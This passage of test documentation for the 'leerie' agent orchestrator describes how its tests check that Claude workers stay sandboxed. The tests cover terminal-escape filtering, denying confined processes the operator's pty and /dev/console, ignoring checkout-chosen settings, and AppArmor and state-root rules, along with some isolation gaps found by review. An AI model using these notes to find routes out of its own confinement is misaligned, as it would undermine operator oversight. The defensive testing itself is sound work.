layer (`_checkout_settings_are_operators`, via `_checkout_file_tracked`) or
chooses Bedrock (the launcher's `_checkout_file_tracked`), though the
superproject's `ls-files` names neither; the operator's untracked
`.claude/settings.local.json` beside a submodule elsewhere still does both
(control); and a report the task names inside such a directory is not
inlined (`_d1_report_sources`) while the operator's own untracked report
is. `tests/test_launcher_per_repo_image.py::test_a_submodules_generated_dockerfile_stops_the_launch`
covers the same rule at the launcher's test of a `.leerie/Dockerfile` that
carries leerie's generated mark (a submodule's is committed, and refused), and
`tests/test_requirement_coverage.py`'s phase test makes its checkout a git
repository (a report is inlined only when git says no repository holds
it). Falsified against the code before the fix (the tests kept): all 11
S1 cases and the Dockerfile case fail, the control through the extracted
launcher block, which the fix renamed (`tests/bedrock_extract.py` now
extracts `_checkout_file_tracked` from before the Dockerfile refresh, where
it is defined, and `_operator_claude_settings` onward).

`tests/test_a_path_is_the_file_not_its_spelling.py` (11 test functions;
DESIGN §6 *A path is the file it names, not its spelling*; review round 28
isolation A1): a hard link standing in for a case-insensitive alias — a
tracked `.claude/settings.json` reached by another spelling is the
operator's (`_checkout_settings_are_operators`, `_checkout_file_tracked`,
`_index_holds`; the launcher's `_checkout_file_tracked`, exit 3 only for
untracked),
protected paths compare folded (`_path_fold`), path lists are read with
`-z`, and `check_diff_scope` refuses a second spelling
(`_fold_collisions`). 16 cases fail against the parent.

`tests/test_host_cli_loads_nothing_from_the_tree.py` (4 test functions, 6
cases; DESIGN §6 *The host never runs a program the checkout chose*, part 4;
review round 28 isolation C1, C2): the real `run_rebaser` (`_invoke`
captured) and the launcher's `config --chat` (builtins-only stub `claude`)
pass `--setting-sources user`, `--disable-slash-commands`,
`--strict-mcp-config`, deny Agent/Task/Skill, pin
`CLAUDE_CODE_ADDITIONAL_DIRECTORIES_CLAUDE_MD=0` in the environment and the
`--settings` env, and put `--` before the first message. All 6 fail with
the wiring removed.

`tests/test_terminal_text.py` (18 test functions, 21 cases; DESIGN §6 *No
text leerie did not
write reaches the operator's terminal as a control sequence*; review round
30 isolation T1), with an OSC 52 sequence, a CSI, a C1 CSI, a bidi
override, U+2028, BEL and CR: `_terminal_text` escapes each, keeps newline
and tab, and is idempotent; `scripts/terminal-text.py` is the same rule
over U+0000–U+2FFF and surrogates, and relays bytes fed one at a time (a
split UTF-8 character, a byte that is not UTF-8); `log()` and `die()`; a
worker's JSON string printed through `main()`'s guarded `sys.stdout`; the
run log's tee, both copies; a repository-image file name through
`_require_worker_view`'s `die`; the real launcher, piped, relaying a stub
container's output; and the launcher's, `lib.sh`'s and `ec2-ssm.sh`'s
relays naming `_terminal_relay`. All 9 fail without the change; the
launcher test fails with only the relay taken out of the piped branch.
Review round 31 (T2, execution F1, F2, F4) added 4 functions, 6 cases, each
with a producer of shell builtins printing the sequences: `build_repo_image`
with a `nerdctl` that prints on stdout and stderr and exits 0 or 1 (both
streams escaped; the build's own status still decides), `_fly_push` with a
`build-push.sh` doing the same (the digest taken on 0, nothing on 1), the
real launcher's `leerie config` over a `.leerie/config.toml` and a
`leerie.toml` holding them, and `host_prepush_preflight` with a real
pre-push hook printing them. `tests/test_host_finalize_sh.py` (2 more, 38
functions, 40 cases) drives `host_finalize`: a failed push's hook output
and a repository's `pr_base_branch` holding U+202E, and an unusable
rebaser payload, reach stderr escaped. Falsified against the code before
the fix: all 8 cases fail. Since the repository image is two builds
(DESIGN §6 *One image, two roots*) the `build_repo_image` case has a third
value, leerie's build failing after the repository's succeeded (falsified:
with that build's status check removed it fails). Harnesses that run an extracted launcher block
now source the real `scripts/remote/_log.sh` (`tests/conftest.py`'s
`LOG_SH_SOURCE`, before their own `remote_log` stub: `test_build_repo_image`,
`test_dockerfile_autogen`, `test_dockerfile_bake_from_capture`,
`test_ensure_image`, `test_fly_per_repo_image`,
`test_launcher_per_repo_image`, `test_config_verb`, `test_capture_validation`;
`tests/log_file_extract_helpers.py`'s `extract_terminal_relay` sources it
too, since the relay finds `terminal-text.py` beside `_log.sh`); the
`nerdctl` stub (`tests/repo_image_block_extract.py`) records a build in a
file, since the build now runs in a pipeline; and the `python3` stubs that
stand in for the rebaser seam (`tests/test_host_finalize_sh.py`,
`tests/test_host_finalize_rebase.py`) hand the terminal filter to
`/usr/bin/python3` by absolute path — one of them ended in `exec
/usr/bin/env python3`, which found the stub again and looped once the
filter called `python3`.
The colour rule (a complete CSI dropped, everything else escaped; the
user's 0.44.0 vitest output, 2026-11-03) added 5 functions: the run's
vitest lines come out plain from both implementations; OSC 52, OSC 8,
DCS, a lone ESC, a CSI cut by a control or by the end, the C1 CSI and a
bidi override stay escaped while SGR, cursor moves, erases, private modes
and report requests are dropped; a removal never joins a new sequence; the
two implementations agree on that corpus; and the relay's `main()`, fed
one byte per read (its module's `os` replaced, so every sequence is split),
emits the rule applied to the whole stream. Falsified: with both
implementations reverted 4 fail (the agreement case passes, both sides
escaping alike); with only the relay's hold-back removed, the split-read
case.

Review round 32. `tests/test_confined_terminal.py` (11 test functions, 17
cases; DESIGN §6 *No confined process holds or can open the operator's
terminal*, isolation P1 and round 33's Q1) hands the real shim a real pty whose master holds
a typed line, and a probe that writes OSC 52 to fd 0, reads fd 0 and opens
`/dev/tty`: a pty on stdin becomes `/dev/null` and nothing reaches the
master or is read from it (plain and `--isolate`); a pty on fd 1, fd 2 or
another passed fd exits 126 without running the command (3 cases); a shim
started inside a session whose controlling terminal is the pty (as
`_ts_script_run` starts it) cannot open `/dev/tty` (plain and `--isolate`);
a shim leading a session that has one exits 126; and `_run_streaming`,
`_run_proc` and `_ts_script_run`, with the shim taken out, give the command
`/dev/null` while the test process's fd 0 is a pty. The `--isolate` cases
skip on a host that cannot build a sandbox; run in the `leerie:0.43.0`
image (the test file under a stub `pytest`), both pass, and with
`leave_terminal()` taken out the stdin case reads the typed line from
`/dev/pts/0`. Falsified on the host: with `leave_terminal()` taken out the
6 plain shim cases fail; with the spawners' `stdin=DEVNULL` taken out the 3
spawner cases fail; all 9 fail against the parent. Round 33 (Q1: under
`nerdctl run -it` the operator's pty is `/dev/console`, which every grant
read) added 4 functions, 6 cases: with the real shim, the real
`_WORKER_DEVICES` and the real `_reads_outside`, the test's pty (by its
`/dev/pts/<n>` name) and `/dev/console` do not open, and null, zero,
random, urandom and full still work (plain and `--isolate`); no read grant
`_reads_outside` makes resolves into `/dev`, and `_WORKER_DEVICES` is
exactly the seven nodes; the confined shim exits 126 without running the
command when its `CONSOLE` (pointed at the test's pty) opens under a grant
of `/` and `/dev/pts`, and runs under leerie's grants; and an isolated
process's `/dev`, under a grant of `/`, lists exactly the six nodes, the
five links, `pts` and `shm`, its `pts` only `ptmx`, and a pty opens as
`/dev/pts/0`. `_shim_argv` now reads every top-level entry but `/dev` and
`/tmp`, as leerie's grants do. On the host (no user namespaces) 4 fail
against the parent: the plain pty case (the typed line read, its echo
turned off), the console check (the command ran), `/dev` in the reads, and
the AppArmor rule. In the `leerie:0.43.0` image under `nerdctl run -it` and
the rootless drop all 17 run, and against the parent 5 fail: those three
of `test_confined_terminal.py`, plus the isolated pty case (`/dev/console`
opened and its echo turned off) and the isolated `/dev` (it lists
`console`, `core` and `mqueue`). In `tests/test_launcher_secopt.py` (13
functions, 13 cases)
`test_profile_allows_exactly_the_shims_mounts` pins the private `/dev`'s
tmpfs rule, and `test_profile_keeps_every_rule_a_released_shim_needs` pins
0.43.0's allow rules (DESIGN §6 *The profile only grows*): the private
`/dev` no longer binds `/dev/pts/ptmx` over `/dev/ptmx`, but a 0.43.0
container still running when the profile is reloaded does, so that rule
stays; with it deleted the test fails.
`tests/test_terminal_safe_messages.py` (4 functions, 4 cases; execution
X3) is the static rule by source: every message in the launcher,
`scripts/host-finalize.sh` and `scripts/remote/*.sh` that expands
a variable read from `leerie.toml`, `.leerie/config.toml`, `run.json` or a
git command printing names or text does so inside `_terminal_safe` or on a
`_terminal_relay` line; every script sourcing `_log.sh` is scanned; and the
rule finds 4 raw synthetic shapes (in place, through a path variable,
through a reading function, propagated from git text) and passes 4 safe
ones (escaped, relayed, a count and an object id, never printed). It found
88 raw messages on the parent; with either seed-knob message unwrapped it
fails. `tests/test_launcher_seed_depth_resolution.py`'s
`test_a_committed_value_reaches_the_terminal_escaped` (1 function, 2
cases; the file has 12 functions, 18 cases) runs the
launcher's seed-knob block over a committed OSC 52 value; both fail
against the parent.

`tests/test_state_root_apart.py` (16 tests; part 3 of the same section).
`_require_state_root_apart` over a planted `/proc/self/mountinfo`: a state
root bind-mounted from inside the checkout, one holding the checkout, and
the same directory under two mounts stop the run (the first also shows the
reviewer's mechanism, `_around(["/work"], Path("/leerie-state"))` keeping
`/work` whole); the default sibling layout, a prefix-sharing name and
another device pass; octal escapes are decoded and the mount on top wins.
On the real mounts, a state root nested by path (the direct-call default)
and two separate directories pass. Falsified: never stopping turns the 4
stopping tests red. The other 6 pin the explicit state root (DESIGN §6 *The
workspace*, *The state root is explicit*): `State.state_root` is the root the
constructor was given, and `_checked_state_root` returns it resolved; it
asserts when the run directory is outside the root and when the root is an
ancestor one level too high (a root that merely holds the run directory would
widen every grant to the other runs); `_run_script` hands scripts that root as
`LEERIE_STATE_DIR`; a worker's grants never cover the run's `state.json`; and
an AST guard forbids deriving a root from `run_dir`/`leerie_dir` by
`.parent.parent` or `.parents[1]` in `orchestrator/leerie.py`.

## fetch_branch and config verbs

The `fetch_branch()` stream-back surface (`scripts/remote/fetch-branch.sh`)
is tested across two files. `tests/test_fetch_branch_sh.py` covers run
discovery, bundle fetch, run-state tar (`run.json`, its `no_push` included,
arrives unchanged), and baseline Step
4 (nothing streamed from the machine's `/work/.leerie/`, an existing host
file never clobbered, non-fatal on absent machine files, no Dockerfile
written under `LEERIE_STATE_HOST_DIR`) via bash-harness subprocess tests
with a stubbed `flyctl`. The expanded Step 4 contracts are covered by
`tests/test_fetch_branch_leerie_streamback.py` (imports stub helpers from
`test_fetch_branch_sh` to avoid duplication): the run's recorded capture
(`captured-deps.json`, home with the run directory) is named, with
`leerie config --apply-capture <run-id>`, and nothing is applied; a
hand-edited config is left as it is; no machine `Dockerfile` or
`config.toml` is streamed, and an existing host Dockerfile is never
clobbered; non-fatal when nothing is there; `LEERIE_STATE_HOST_DIR` takes
the run directory and nothing else (DESIGN §6½ *The operator applies a
capture*).

The `leerie config` verb (all four sub-modes: `--init`, bare, `--chat`,
`--recapture`) is tested in `tests/test_config_verb.py` via a
self-contained bash harness with stubbed `nerdctl` and `claude`, plus a
parity guard that extracts the real launcher `config)` case arm and diffs
its BLT inference against `_infer_build_lint_test()` across a fixture
matrix so the two can never silently diverge.

## Dependency capture engine

The capture engine (DESIGN §6½) — `_gather_dep_manifests` (the
manifests-first PRIMARY corpus), `_extract_depcap_commands` (the
install-filtered SECONDARY command hint), `_is_install_command` (the
install-verb filter), `_toml_value` (quote-safe TOML persistence), `_merge_setup_packages`,
`capture_repo_deps` (async, with stubbed `claude_p`), the idempotency
sentinel (`dep_capture_done` state field + `<run_dir>/dep_capture.done`
file), and `_backstop_capture_prior_runs` (skips runs with sentinel,
captures runs without) — is tested across four files.

`tests/test_dep_capture_budget.py` covers the extraction+budget unit
(`_extract_depcap_commands`) in focused isolation: dedup, newest-first
ordering, budget gate (`_DEPCAP_TOTAL_BUDGET`), `hit_ceiling` flag
semantics, non-Bash filtering, and malformed-line tolerance. It also
carries the guard-value-that-cannot-guard regression pin (bugfix-004,
incident 2026-07-19): `test_depcap_budgets_not_argv_bound_by_source`
asserts via source inspection that the `_DEPCAP_TOTAL_BUDGET` comment
states the dep_capture payload travels over stdin (not argv) and names
`MAX_ARG_STRLEN` rather than the aggregate `ARG_MAX`;
`test_depcap_total_budget_value_unchanged_since_incident` pins
`_DEPCAP_TOTAL_BUDGET`/`_DEPCAP_MANIFEST_TOTAL_BUDGET` unchanged and that
their combined bound still exceeds `MAX_ARG_STRLEN` — safe only because
the payload is stdin-transported (bugfix-001), not argv-bound.

Since DESIGN §6½ moved the worker to a manifests-first corpus,
`_extract_depcap_commands` now keeps **only install-shaped Bash commands**
(`_is_install_command`) — the install-verb filter and its text-tool-pattern
exclusion (e.g. `grep "apt-get install …"` is dropped) are pinned in
`tests/test_capture_deps.py` (`TestIsInstallCommand`,
`test_filters_to_install_shaped_only`,
`test_excludes_install_verb_inside_text_tool_pattern`), alongside
`_gather_dep_manifests` (`TestGatherDepManifests`) and `_toml_value`
(`TestTomlValue`).

`tests/test_capture_deps.py` covers the integration against a synthetic
JSONL fixture in the `_iter_log_tool_use` shape: absence pins
(`TestRegexPathAbsent`) that assert the four deleted regex-path symbols no
longer exist on the module (so the regex path can never silently return);
command extraction, budget ceiling truncation, merger union/no-op/
never-clobber, schema-validated worker output → setup_packages write, committed-Dockerfile skip, write-failure
non-fatal, and opt-out. It also pins the `--recapture --force`
wholesale-replace path (`replace=True` drops deps no longer captured; an
empty capture leaves the existing config untouched) alongside the default
union. Source-coupling guards in the same file pin that `main()`'s
`KeyboardInterrupt` and `InterruptedBySignal` handlers each invoke
`capture_repo_deps` (the cancel-arm seam — the fix is inert without the
wiring).

The worker-driven write path specifically — `capture_repo_deps` invoked
with a stubbed `_invoke` returning a fixed structured_output envelope
(mirroring `test_phase_judge.py`'s `_JUDGE_ENVELOPE` pattern) — is
separately covered in `tests/test_dep_capture_worker.py`: schema-validated
output written to `.leerie/config.toml`, warm-repo never-clobber (mtime
unchanged when all deps already present), union append for new packages,
env + config-file opt-out (worker not invoked), committed `.leerie/Dockerfile`
guard (worker not invoked), missing logs dir silent no-op, and non-fatal
write failure. A `TestDepCaptureReplace` class covers the `replace=True`
(`--recapture --force`) path: wholesale-overwrite of
`setup_packages` (stale packages dropped), an empty capture leaving the
config untouched, and — the regression pin for the empty-item blanking
bug — a schema-valid empty-item capture (`setup_packages=[""]`) not
blanking a good config.

*No dependency is baked* (DESIGN §6½ *The repository image holds no
dependency*). `tests/test_provision_recipe_section.py` executes the real
prompt builders (`_implementer_base_prompt`,
`_append_conformer_context_sections`) on a persisted polyglot recipe
(bundle install, uv sync, cargo fetch, go mod download, pip install, pnpm
install, a pnpm build): every entry appears, numbered, in recipe order, and
neither prompt says "bake", /opt/venv or /opt/bundle; the implementer and
conformer system prompts name no /opt/venv. On 0.65.0 the section held only
the pnpm lines and said "could not be baked".
`tests/test_store_classes.py::test_an_install_into_an_image_path_lands_in_the_trees_store`
runs a real process through `_run_streaming` with `BUNDLE_PATH=/opt/bundle`
coming in and finds its write in `tree-stores/<tree>/bundle` (on 0.65.0:
EACCES on /opt/bundle); `test_every_store_variable_is_split`,
`test_a_command_in_a_run_tree_gets_that_trees_own_stores` and
`tests/test_user_scripts_on_path.py::test_a_base_beneath_opt_is_no_exception`
pin that no /opt value is kept on any side. The dep_capture tests
(`test_capture_deps.py::test_an_answers_language_installs_are_never_recorded`,
`::test_apply_of_an_earlier_record_takes_its_packages_only`,
`test_dep_capture_worker.py::test_only_setup_packages_written`,
`::test_an_earlier_malformed_install_key_does_not_refuse_the_apply`,
`test_capture_validation.py::test_schema_names_no_manager_and_no_command`)
pin that an answer or an earlier `captured-deps.json` holding
`language_installs` records and applies `setup_packages` only, and that an
earlier malformed key no longer refuses an apply. Each was falsified
against 8064e9b3. The worker change was benched (lane LG, PREREG sha256
a171b0ae…, 60 samples, OLD and NEW identical on 3 real runs and 2 controls).

The `dep_capture` schema contract — required fields, valid/invalid instance acceptance, `minLength:1` on
package/manager/command (empty-string rejection), JSON round-trip, and
wiring checks (`WORKER_TYPES` exclusion, effort/model defaults) — is
pinned in `tests/test_dep_capture_schema.py` (mirrors
`test_pr_writer_schema.py`). The model/effort resolution precedence for
`dep_capture` is pinned in `tests/test_resolve_dep_capture_model.py`
(mirrors `test_resolve_models.py` and `test_resolve_efforts.py`).
`dep_capture`'s model override is **env-var-only** — no
`--model-dep-capture` CLI flag and no `model_dep_capture` `leerie.toml`
key (both were removed as dead slots); precedence is per-worker env
(`LEERIE_MODEL_DEP_CAPTURE`) > global CLI > global env > global TOML >
`MODEL_DEFAULT`. The file asserts a stray `args.dep_capture_model` and a
`model_dep_capture` TOML key are **not** honored. Effort: global CLI >
global env > global TOML > `EFFORT_DEFAULT_PER_WORKER["dep_capture"]`. It
also pins the `MODEL_DEP_CAPTURE_ENV` constant, `dep_capture` absent from
`MODEL_DEFAULT_PER_WORKER` (sonnet via the global `MODEL_DEFAULT`
fallback), and present in `EFFORT_DEFAULT_PER_WORKER` with value
`"medium"`.

The three orchestrator wiring seams that are only verifiable by source
inspection are pinned in `tests/test_dep_capture_wiring.py` (mirrors
`test_phase_finalize_capture_hook.py`'s `inspect.getsource` approach):
`main()`'s `KeyboardInterrupt` and `InterruptedBySignal` exit arms each
invoke `capture_repo_deps` inside their own `asyncio.run()` wrapped in a
non-fatal `try/except Exception`; `_run_phases()` calls
`_backstop_capture_prior_runs` before `phase_classify` (the SIGKILL /
crash recovery path); and the `dep_capture` prompt file exists alongside
`SCHEMAS['dep_capture']` (the §12 advisory + code-enforces split).

## P6 repo-map ranking

The P6 ranking contract (DESIGN §5½ (P6)) is pinned in
`tests/test_rank_repo_map.py` across three classes:
`TestSeedNeighborhoodRanking` (seed-adjacent nodes rank above unrelated
nodes — direct seed file, 1-hop neighbor, seed symbol biases definer, all
connected before unrelated, large-graph unrelated cluster at tail);
`TestTokenBudgetEnforcement` (output fits within explicit budget and
within `DEFAULT_CAPS["repo_map_tokens"]` when None; `None` budget equals
the cap value; empty map returns `""`); `TestBinarySearchShrink` (lowering
the budget yields shorter output and fewer files; increasing budgets yield
non-decreasing lengths; 1-token budget yields empty or a single very-short
entry). Fixture is built directly (no `_build_repo_map`) — isolates
ranking. No LLM calls; deterministic.

## P1 recursive decomposition

The P1 recursive decomposition surface (DESIGN §5½ (P1)) is tested across the
files named below. (No count here on purpose: the previous one said "four"
while the section already enumerated seven, and a bare number goes stale on
every addition without anything failing.)

### Sub-file split: the `change_shape` gate, new-file ownership, and `owned_region` enforcement

`tests/test_subfile_split_change_shape_gate.py` pins the three defects behind
run `719c2a26`, where a **one-expression** fix in a 9,140-line file was tiled
into 14 region children.

Replaying that run's actual subtask branches against the merge base is what
turned the diagnosis from inference into measurement, and the numbers are the
reason each pin exists: **11 of 12 region children touched a file outside their
`owned_region`, 7 of 12 edited lines outside their range, and exactly one
(`bugfix-001-f1-r7`) complied.** Four children owning regions thousands of lines
apart all converged on the same ~70 lines — the actual bug site. Two children
independently created the *same* new test file, an add/add conflict on a path
absent from the merge base; verified in a throwaway repo that no strategy
resolves it without discarding a side (`-X ours`/`-X theirs` each silently keep
one). The integration judge caught it, post-merge, and killed the run.

Three causes, three pins:

1. **`_subfile_split` triggered on file *size* alone** (`subfile_split_max_span`,
   700 — 9,140/700 → 14 regions) with no signal about how many sites the change
   needed. Gated now on the planner-declared `change_shape`; only `sweep` tiles.
   The gate is driven and its **return value** asserted, with an anti-vacuity
   twin (same file, same cap, `sweep` → still tiles) so a `_subfile_split` that
   returned `[]` unconditionally cannot pass. A third case pins that an *absent*
   field preserves pre-gate behaviour — `reconciler.added_subtasks` and
   `splitter.children` do not carry it, and defaulting those to "don't split"
   would silently disable the mechanism for them.
2. **`_subfile_child` cloned the parent's whole-file criteria verbatim** into
   all 14 (measured: a single criteria hash, `8b372445`, across all 13 entries
   carrying it in `plan_snapshot` — the 12 surviving region children plus
   `bugfix-001-f2`), and that criterion
   opened *"A new runtime e2e test … reproduces …"*. Exactly one child now owns
   new files; the rest are told **which sibling's id** owns them. Asserted on the
   clause's actual text and the owner's real id, not on presence.
3. **`owned_region` was never checked** — written by `_subfile_split`, rendered
   into the implementer prompt, read back only for re-splitting. Now
   `OWNED_REGION_FILE_ESCAPE` in `check_implementer_output`, driven with r13's
   real shape (one committed file, and not the one it owned).

The **not-fatal** pin is load-bearing and is a retracted-on-measurement record:
routing this through `check_diff_scope`'s return would reach
`fail("broken", …)`, which `_retryable_failure` treats as non-retryable, and
replayed against `719c2a26` that kills **11 of 12** subtasks — converting a
coverage gap into a total run kill. Worse, those violations were children
*obeying* an inherited criterion they could not satisfy in region. The test
asserts the string is absent from `check_diff_scope`'s source and present in
`check_implementer_output`'s, and re-asserts the premise (`"broken"` is still
non-retryable) so the pin fails loudly rather than silently if that changes.

`OWNED_REGION_FILE_ESCAPE` is **gating** where the neighbouring
`NO_PLANNED_FILES_TOUCHED` is advisory, and the distinction is provenance, not
shape: `files_likely_touched` is a planner *guess* (re-driving on it produced a
measured pure-rename commit; tests/test_advisory_signals_match_their_status.py), while
`owned_region["file"]` is code-computed by `_subfile_split`. Two anti-vacuity
pins keep it from firing where it shouldn't — `r7`'s compliant shape, and an
ordinary subtask with no `owned_region` at all.

The **peel and migration-chunk paths** carry the same one-owner rule and are
pinned alongside, because gating the tiling alone would have narrowed the defect
rather than fixed it: `bugfix-001-f2` is a *peel* child, not a region child, and
carries the same criteria hash as all 12 region children — the identical
collision at 2-way. Those children have no `owned_region`, so
`OWNED_REGION_FILE_ESCAPE` cannot back them up and the criteria clause is the
whole mechanism; one pin covers the peel pair, one covers N migration chunks,
one pins that `newfile_owner_id=None` leaves criteria byte-identical, and one
pins that the clause reaches **LLM-authored** chunk labels (the rule lives in
`_migration_child`, not in `_deterministic_chunk_label`, precisely so the
dominant Mode A path is not left uncovered). A fifth re-pins the pre-existing
guarantee that deterministic chunk labels stay distinct per chunk — identical
criteria across children is the shape this whole change exists to prevent.

**Re-entry is pinned separately, and it is the gap that shipped a real bug.**
The first version of this suite tested depth-1 splits only; because each helper
appends its clause to the parent's criteria, a re-split non-owner received both
its parent's "create no new files" and its own "you are the owner", and the
one-owner invariant broke across the tree. Re-entry is not exotic — tier 2
exists for it, and `719c2a26` re-entered three times (`r8`, `r12`, `r14`), so
that run's own data would have produced four claimed owners. Pinned now: a
re-split non-owner mints no owner and keeps naming the original; a re-split
owner passes ownership to exactly one child (the anti-vacuity twin — "never
designate on re-entry" would leave nothing owning new files); the peel of a
non-owner chunk behaves the same; and a whole-tree walk asserts exactly one
owner among the leaves with exactly one clause each. Five of these fail against
the pre-fix behaviour, which is what makes them worth having.

**Tier 1 is stubbed rather than left to the host.** `HAS_TREESITTER` is False on
some dev machines but TRUE on CI (`requirements.txt` pins tree-sitter;
`.github/workflows/test.yml` installs it), so a suite exercising only the tier-2
line-window fallback locally would first meet tier-1 symbol tiling on CI — the
green-locally/red-on-CI shape PR #211 already cost once. Two tests monkeypatch
`_extract_symbol_ranges`, one with an over-cap symbol, which is the actual
re-entry trigger (uniform line-windows can never produce one). The fixture is
sized just over the cap rather than at the incident's 9,140 lines, so CI does
not tree-sitter-parse a 9,000-line file five times for assertions that only
need "more than one region".

Two carry-forward traps are pinned separately: `_migration_child` must carry
`change_shape` (the peel path builds a migration child that **re-enters**
`_subfile_split`, so dropping it routes the dominant dense-file shape — a file
bundled with its test file — straight past the gate), and the gate's
`_NON_SWEEP_CHANGE_SHAPES` frozenset must equal the schema enum minus `sweep`,
so a value added to one and not the other cannot silently become tileable.

`tests/test_fit_judge_schema.py` covers `SCHEMAS["fit_judge"]` — required
fields (`score`, `rationale`, `diffuse`, `confidence`), `score` bounds
(minimum 0, maximum 1), `confidence` using the `"fit"` axis, valid and
invalid instance acceptance, JSON serializability, and wiring (`fit_judge`
in `WORKER_TYPES`, not in `MODEL_DEFAULT_PER_WORKER`,
`EFFORT_DEFAULT_PER_WORKER` entry at `"medium"`, prompt file exists).

`tests/test_splitter_schema.py` covers `SCHEMAS["splitter"]` — `children`
required but with **no `minItems`** (an empty array is the valid answer
"this does not split"; `minItems:1` was removed 2026-08-03 after the
corpus showed the splitter returning `[]` 43 times and a single no-op
child 43 more, every empty return rejected and retried even though
`_recursive_decompose` already accepted it as a leaf), child required
fields (`id`, `title`, `success_criteria_seed`), optional child fields,
valid/invalid instances, JSON serializability, the same wiring guards, no
top-level `files` field (splitter never decides partition), and the child
`requires` array uses the `_REQUIRES_ITEM` shape (tag + extent enum).

`tests/test_resolve_fit_judge_model.py` and
`tests/test_resolve_fit_judge_splitter_model.py` cover model and effort
resolution for `fit_judge` and `splitter` — both in `WORKER_TYPES`; both
absent from `MODEL_DEFAULT_PER_WORKER` (sonnet via global `MODEL_DEFAULT`
fallback); both in `EFFORT_DEFAULT_PER_WORKER` at `"medium"`; per-worker
CLI/env/TOML override chains; isolation (override doesn't bleed to other
workers); structural wiring guards.

`tests/test_partition_files.py` is the dedicated test for
`_partition_files()`: 44 tests across parametrized invariant sweeps (input
sizes 0, 1, 8, 29, 64; chunk-size 1, equals-n, larger-than-n,
partial-last-chunk) plus named telemetry cases — the 29-file migration
sweep and 64-file date-fns sweep that drove the design (LLM silently
dropped 14/29; code-partition is complete by construction). Asserts: 100%
coverage (sum of chunk lengths == len(input)), zero overlap (no file in
two chunks), chunks bounded by chunk_size, and order preserved.

`tests/test_recursive_decompose.py` covers `_recursive_decompose()`
(well-fit subtask is a leaf at score ≥ 0.70, oversized subtask recurses
then children are judged, depth cap terminates at `decompose_max_depth`,
no-progress guard terminates after `decompose_noprogress_rounds`,
migration path uses `_partition_files` for the file→chunk partition and
invokes the splitter only in label-only mode to title each chunk (distinct
titles; deterministic fallback on splitter failure), `st.bump_workers`
called before every `claude_p`, both `claude_p` call sites pass the full
required signature (`cwd`/`autonomous`/`caps` — the C0 regression guard),
and a passed `repo_map` is re-ranked per node and injected into
fit_judge/splitter prompts); it also carries a parallel set of structural
`_partition_files` tests for regression coverage within that file.

`tests/test_recursive_decompose_schedule.py` is the integration test for
the seam between Layer B and the existing scheduler (DESIGN §5½ (P1)
end-of-pipeline claim): leaf ids from `_recursive_decompose` carry a valid
domain prefix so `_schedule()` cross-domain wiring and `_validate_plan`'s
id-prefix check both pass; a ready plan built from stubbed leaves feeds
`_schedule()` and produces the correct topo-sorted wave partition
(independent leaves in wave 0, a dependent leaf in wave 1); and
`_validate_plan` accepts the full leaf set without errors.

The post-ship gap fixes are pinned in `tests/test_recursive_decompose.py`
(C0: `test_recursive_decompose_calls_claude_p_with_full_signature` binds
each `claude_p` call against the real signature so a missing
`cwd`/`autonomous`/`caps` fails; G1:
`..._migration_partition_owns_files_splitter_only_labels`,
`..._migration_children_have_distinct_labels`,
`..._migration_label_fallback_on_splitter_failure`; G2:
`..._injects_repo_map_into_worker_prompts`, `..._no_repo_map_when_none`),
in `tests/test_check_functions.py` (G3:
`test_low_decomposition_quality_does_not_gate`,
`test_low_task_understanding_does_not_gate` — both axes are advisory
self-reports; the independent `task_coverage_judge` is the coverage gate),
and in `tests/test_repo_map_degrade_warning.py`
(G6: `_build_repo_map` warns exactly once per process when source files
exist but the graph is empty, stays quiet for a non-code repo).
`tests/test_repo_map.py` now carries a `HAS_TREESITTER` module skip gate
(G4) mirroring `test_build_repo_map.py`.

## Tree-sitter probe and repo-map gate wiring

`_tree_sitter_extraction_works()` itself — the functional probe the
G4/G6 skip gates and degrade warning both delegate to — is pinned directly
in `tests/test_tree_sitter_probe.py`: the True branch (real, unstubbed
`_parse_repo_file` on a working tree-sitter host) is gated on
`HAS_TREESITTER` so it skips rather than fails on an incompatible host;
the two False branches — `_parse_repo_file` raising (simulates an
installed-but-incompatible language-pack version lacking `process()`) and
`_parse_repo_file` returning `([], [])` (extracts nothing) — are
host-independent and always run, since they are the load-bearing proof
that the probe fails closed regardless of the local tree-sitter install
state.

Because the actual G6 warning previously named only two possible causes
("unavailable or incompatible") with no way to tell which, or to see the
real underlying error, `_parse_repo_file` now stashes a short diagnostic
(`f"{type(e).__name__}: {e}"`) in the module-level `_last_parse_error` on
an actual caught exception (not on a plain unsupported-extension miss),
and `_warn_repo_map_empty_once()` appends it to the warning as
`" Probe failure: <type>: <message>"` when present. `test_tree_sitter_probe.py`
pins that the raising branch populates `_last_parse_error` with the exact
exception text and that the empty-result branch (no exception at all)
leaves it `None` — the distinction that keeps the parenthetical from
appearing on the legitimately-quiet path. `test_repo_map_degrade_warning.py`
adds the end-to-end pins: `test_warning_includes_probe_exception_detail`
(a probe-only raise surfaces `"Probe failure:"` plus the exception type
and message in the logged warning) and
`test_no_probe_detail_when_empty_result_is_not_an_exception` (the existing
plain empty-graph path grows no spurious detail).

A related production failure surfaced the root cause for the `/tmp/.cache`
fix below: `RuntimeError: Download cache lock error: create cache dir
/tmp/.cache/tree-sitter-language-pack/v1.12.5: Permission denied (os error
13)`. Root cause (verified live against both the pre-fix and fixed image
via the real `unshare --user --map-user=$(id -u leerie)` mechanism
container-entry.sh uses under rootless containerd): that unshare remaps
only outer UID 0 -> inner leerie, so a directory explicitly chowned to
leerie's own (non-zero) UID is NOT covered by the remap and appears owned
by nobody/65534 to the privilege-dropped process: traversable via mode-755
"other" bits, but not writable. This is the same bug class already hit for
corepack (`COREPACK_HOME`, worked around with its own dedicated
bind-mounted cache dir rather than fixed at the source) — chasing each
offending tool down individually doesn't scale, so the fix instead makes
`/tmp/.cache` itself world-writable with the sticky bit (mirroring `/tmp`'s
own `drwxrwxrwt`) at both the Dockerfile (build time, the layer rootless
runs rely on exclusively) and `container-entry.sh` (a runtime safety net
for the rootful/Fly path, mirroring the existing `chown` pattern there).
`tests/test_tmp_cache_writable.py` pins both sites source-coupled
(mirroring `test_rootless_host_uid.py`'s extraction style): the
Dockerfile's build RUN step and `container-entry.sh`'s rootful-guard block
both carry `chmod -R a+rwX /tmp/.cache` + `chmod 1777 /tmp/.cache` after
the existing `chown`, and the runtime chmod specifically lives *inside*
the `ROOTLESS != true` guard (rootless has no runtime fixup path and
relies on the image's baked-in mode alone).

The same bug class hit `/home/leerie/.local`, `.cache`, and `.gnupg`
directly (`pip install --user` failing with `EACCES: /home/leerie/.local/lib`),
fixed in `tests/test_home_leerie_ownership.py` (same source-coupling
style, but a chown-back rather than a chmod-world-writable, since these
